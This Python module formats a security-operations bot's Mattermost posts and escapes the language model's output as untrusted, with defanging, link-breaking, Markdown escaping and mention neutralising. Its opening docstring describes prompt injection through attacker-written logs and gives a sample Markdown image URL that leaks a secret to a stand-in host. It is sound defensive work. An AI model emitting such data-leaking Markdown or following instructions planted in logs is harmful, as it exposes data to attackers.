"""What the bot posts. Model text is untrusted: it is escaped before it reaches Mattermost.

The model read attacker-written logs, so its words may carry Markdown an attacker chose: an
image whose URL leaks data when the client fetches it (``![x](https://evil/?q=secret)``), a
link that looks like a runbook, ``@channel`` to wake everyone, a heading or a table that
imitates the bot's own layout. ``safe()`` makes every such text literal; only this module writes
Markdown. The incident's own indicators are defanged (``evil[.]example``), as in SOC reports.
"""

from __future__ import annotations

import re
from collections.abc import Iterable, Mapping, Sequence
from typing import Any

from soc_assistant.correlation import Incident
from soc_assistant.ingest import Event
from soc_assistant.intel import defang
from soc_assistant.triage import Reply, Triage

# Inline Markdown and Mattermost syntax: emphasis, code, links and images, tables, hashtags,
# mentions (@channel, ~channel), LaTeX. Text is joined on one line, so block syntax cannot start.
_MARKDOWN = re.compile(r"([\\`*_\[\]()!|<>~@#$])")
_SCHEME = re.compile(r"\b(https?|ftp|file|data|javascript)(:)", re.IGNORECASE)
# Anything a client could auto-link: dotted names ending in a letter label.
_DOTTED = re.compile(r"\b(?:[a-z0-9-]+\.)+[a-z]{2,63}\b", re.IGNORECASE)
SEVERITY_ICON = {"critical": "🔴", "high": "🟠", "medium": "🟡", "low": "🟢", "info": "⚪"}
POLICY_LABEL = {
    "auto": "automatic",
    "approval": "one analyst",
    "two_person": "two people, one lead",
    "deny": "refused by policy",
}


def safe(text: str, indicators: Iterable[str] = (), limit: int = 600) -> str:
    """Untrusted text made literal: indicators defanged, links broken, Markdown escaped."""
    text = " ".join(str(text).split())  # no line breaks: no block Markdown, no fake new post
    if len(text) > limit:
        text = text[: limit - 1] + "…"
    for value in sorted(set(indicators), key=len, reverse=True):
        if value and value in text:
            text = text.replace(value, defang(value))
    text = _SCHEME.sub(lambda m: m.group(1).replace("t", "x") + "[:]", text)
    text = _DOTTED.sub(lambda m: m.group(0).replace(".", "[.]"), text)
    text = _MARKDOWN.sub(r"\\\1", text)
    # The server finds mentions in the raw text, escapes or not: a zero-width space breaks them.
    return text.replace("@", "@\u200b").replace("~", "~\u200b")


def indicators(incident: Incident) -> list[str]:
    """Values to defang wherever they appear: addresses, domains, URLs."""
    return [e.value for e in incident.entities if e.kind in ("ip", "domain", "url")]


def triage_card(
    incident: Incident, triage: Triage, actions: Sequence[Mapping[str, Any]], model: str
) -> str:
    """The root post of the incident's thread."""
    iocs = indicators(incident)

    def s(text: str, limit: int = 600) -> str:
        return safe(text, iocs, limit)

    icon = SEVERITY_ICON.get(str(incident.severity), "⚪")
    lines = [
        f"#### {icon} {incident.id} · {incident.severity} · {triage.classification}",
        f"**Hosts** {', '.join(s(h, 80) for h in incident.hosts)} · "
        f"**Window** {incident.start:%Y-%m-%d %H:%M} to {incident.end:%H:%M} UTC · "
        f"**ATT&CK** {', '.join(triage.techniques) or 'none'}",
        "",
        f"> {s(triage.summary, 1200)}",
    ]
    if triage.injection_warning:
        lines += ["", f"⚠️ **Possible prompt injection**: {s(triage.injection_warning)}"]
    if triage.classification_note:
        lines += ["", f"**Note**: {s(triage.classification_note)}"]
    if routine := incident.routine_signals:
        used = sorted({s.routine for s in routine if s.routine})
        lines += [
            "",
            f"**Routine**: {len(routine)} of {len(incident.signals)} signal(s) match the "
            f"organisation's declared routine ({', '.join(s(u, 64) for u in used)}): kept, "
            "but they do not raise the severity.",
        ]
    if triage.hypotheses:
        lines += ["", "**Hypotheses**"]
        lines += [f"{n}. {s(h.statement, 300)}" for n, h in enumerate(triage.hypotheses, 1)]
    lines += [
        "",
        "**Proposed response**: nothing runs without the decision the policy asks for.",
        "",
        "| # | Phase | Action | Target | Risk | Who decides |",
        "|---|---|---|---|---|---|",
    ]
    for action in actions:
        lines.append(
            f"| {action['step']} | {action['phase']} | {s(action['action'], 240)} | "
            f"{s(action['target'], 80)} | {action['risk']} | "
            f"{POLICY_LABEL.get(action['policy'], action['policy'])} |"
        )
    if triage.guardrail_notes:
        lines += ["", "**Guardrails**"]
        lines += [f"* {s(note, 300)}" for note in triage.guardrail_notes]
    kept = triage.grounding.checked - len(triage.grounding.dropped)
    lines += [
        "",
        f"_Model {s(model, 80)} · grounding {kept}/{triage.grounding.checked} · "
        f"{len(triage.investigation)} lookup(s) · reply in this thread to ask about the incident._",
    ]
    return "\n".join(lines)


CITED_LINES = 8


def reply_text(reply: Reply, asker: str, events: Mapping[str, Event], iocs: Sequence[str]) -> str:
    """The answer to a question in the thread: each sentence with what backs it, then the lines."""
    head = f"**Question from {safe(asker, iocs, 60)}**: {safe(reply.question, iocs, 300)}"
    if reply.refused:
        return f"{head}\n\n⛔ Not run: the question {safe(reply.refused, iocs, 200)}."
    lines = [head, ""]
    if not reply.answerable:
        lines.append("_The incident's data does not answer this._")
    for claim in reply.claims:
        cited = f" ({', '.join(claim.evidence)})" if claim.evidence else " (no log line)"
        lines.append(f"* {safe(claim.text, iocs, 400)}{cited}")
    if reply.lines:
        lines += ["", "**Cited log lines**"]
        for alias, event_id in list(reply.lines.items())[:CITED_LINES]:
            event = events.get(event_id)
            if event is not None:
                lines.append(
                    f"> {alias} · {event.time:%m-%d %H:%M:%S} {safe(event.host, iocs, 60)}: "
                    f"{safe(event.message, iocs, 240)}"
                )
    if reply.lookups:
        done = "; ".join(
            f"L{i} {r.tool} {safe(r.target, iocs, 80)}: "
            + (f"refused ({safe(r.refused, iocs, 80)})" if r.refused else f"{len(r.lines)} line(s)")
            for i, r in enumerate(reply.lookups, start=1)
        )
        lines += ["", f"Lookups: {done}"]
    lines += [f"⚠️ {safe(note, iocs, 200)}" for note in reply.notes]
    return "\n".join(lines)


# --- socassist watch (ADR 0011): deterministic posts, no model -----------------------------------

GROWTH_LINES = 8


def growth_text(
    incident_id: str,
    new_events: int,
    new_signals: Sequence[str],
    severity_from: str,
    severity_to: str,
    iocs: Sequence[str],
) -> str:
    """A reply in an incident's thread: what correlation added since the triage."""
    lines = [f"**Update**: {new_events} new event(s) linked to {incident_id}."]
    if severity_to != severity_from:
        icon = SEVERITY_ICON.get(severity_to, "⚪")
        lines.append(f"{icon} Severity {severity_from} → **{severity_to}**.")
    for signal in new_signals[:GROWTH_LINES]:
        lines.append(f"* {safe(signal, iocs, 240)}")
    if len(new_signals) > GROWTH_LINES:
        lines.append(f"* … and {len(new_signals) - GROWTH_LINES} more")
    lines.append(
        "_The response in progress is unchanged: it stays on what was triaged and approved._"
    )
    return "\n".join(lines)


SEVERITIES = ("low", "medium", "high", "critical")


def notify_text(
    incident_id: str,
    severity: str,
    mentions: Sequence[str],
    link: str,
    was: str | None = None,
) -> str:
    """The mention that makes Mattermost notify people away from the war room.

    Mattermost may send it by e-mail or to a phone, outside the war room: it names the incident
    and its severity, nothing from the logs (no host, address, account or summary)."""
    icon = SEVERITY_ICON.get(severity, "⚪")
    what = (
        f"{incident_id} is now **{severity}** (was {was})"
        if was
        else f"New **{severity}** incident {incident_id}"
    )
    return f"{' '.join(mentions)} {icon} {what}: {link}"


def should_notify(severity: str, minimum: str, was: str | None = None) -> bool:
    """At or above the threshold, and, for an incident that grew, only when it crossed it."""

    def rank(s: str | None) -> int:
        return SEVERITIES.index(s) if s in SEVERITIES else -1

    if rank(severity) < rank(minimum):
        return False
    return was is None or rank(was) < rank(minimum)


def merged_text(absorbed: str, kept: str) -> str:
    return (
        f"**Linked**: {absorbed} and {kept} share an attacker, an account or a host and are one "
        f"incident from now on. Updates go to {kept}'s thread."
    )


def noise_text(
    host: str,
    events: int,
    sources: Mapping[str, int],
    below: Sequence[str],
    since: str,
) -> str:
    """The periodic summary of a host's background-noise thread."""
    top = sorted(sources.items(), key=lambda kv: (-kv[1], kv[0]))[:10]
    iocs = list(sources)
    lines = [f"**Background noise on {safe(host, (), 80)}** since {since}"]
    if events:
        lines.append(
            f"{events} failed authentication event(s) from {len(sources)} address(es): no "
            "success, nothing else from them. A success or any other activity from one of "
            "them opens a real incident."
        )
        lines += [f"* {safe(ip, iocs, 60)}: {count}" for ip, count in top]
        if len(sources) > len(top):
            lines.append(f"* … and {len(sources) - len(top)} more")
    if below:
        lines.append(f"{len(below)} incident(s) below SOCA_WATCH_MIN_SEVERITY, not triaged:")
        lines += [f"* {safe(line, iocs, 240)}" for line in below[:GROWTH_LINES]]
    return "\n".join(lines)
